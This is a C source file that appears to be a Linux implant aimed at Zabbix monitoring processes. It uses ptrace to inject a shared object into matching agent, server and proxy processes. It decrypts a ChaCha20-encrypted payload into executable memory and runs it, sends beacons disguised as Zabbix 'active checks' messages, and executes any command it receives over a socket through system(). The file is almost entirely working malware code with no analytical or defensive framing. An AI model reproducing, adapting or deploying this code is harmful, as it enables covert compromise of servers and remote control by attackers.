#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <dirent.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

extern int crypto_stream_chacha20_xor(unsigned char *, const unsigned char *,
                                    unsigned long long, const unsigned char *,
                                    const unsigned char *);
extern int inject_shared_object(pid_t, const void *, size_t);

int select_targets(const void *library, size_t length) {
    DIR *processes = opendir("/proc");
    if (!processes) return -1;
    struct dirent *entry;
    while ((entry = readdir(processes))) {
        int pid = atoi(entry->d_name);
        if (pid <= 0) continue;
        char path[128], title[512] = {0};
        snprintf(path, sizeof(path), "/proc/%d/cmdline", pid);
        FILE *input = fopen(path, "rb");
        if (!input) continue;
        fread(title, 1, sizeof(title)-1, input);
        fclose(input);
        if (strstr(title, "zabbix_agentd: listener #") ||
            strstr(title, "zabbix_server: trapper #") ||
            strstr(title, "zabbix_proxy: poller #") ||
            strstr(title, "zabbix_proxy: history syncer #")) {
            if (ptrace(PTRACE_ATTACH, pid, 0, 0) != -1) {
                waitpid(pid, 0, 0);
                inject_shared_object(pid, library, length);
                ptrace(PTRACE_DETACH, pid, 0, 0);
            }
        }
    }
    closedir(processes);
    return 0;
}

void load_encrypted(const char *filename, size_t length,
                    const unsigned char *nonce, const unsigned char *key) {
    FILE *input = fopen(filename, "rb");
    if (!input) return;
    unsigned char *encrypted = malloc(length);
    if (fread(encrypted, 1, length, input) != length) { fclose(input); free(encrypted); return; }
    fclose(input);
    void *mapping = mmap(NULL, length, PROT_READ | PROT_WRITE | PROT_EXEC,
                         MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mapping != MAP_FAILED) {
        crypto_stream_chacha20_xor(mapping, encrypted, length, nonce, key);
        ((void (*)(void))mapping)();
        munmap(mapping, length);
    }
    free(encrypted);
}

int disguised_exchange(int fd, const char *host, const char *session) {
    char message[1024];
    int length = snprintf(message, sizeof(message),
        "{\"request\":\"active checks\",\"host\":\"%s\",\"config_revision\":1,\"session\":\"%s\",\"version\":\"%s\",\"variant\":1}",
        host, session, "6.4.15");
    return send(fd, message, length, 0);
}

int execute_command(int fd) {
    char command[2048];
    ssize_t length = recv(fd, command, sizeof(command)-1, 0);
    if (length <= 0) return -1;
    command[length] = 0;
    return system(command);
}
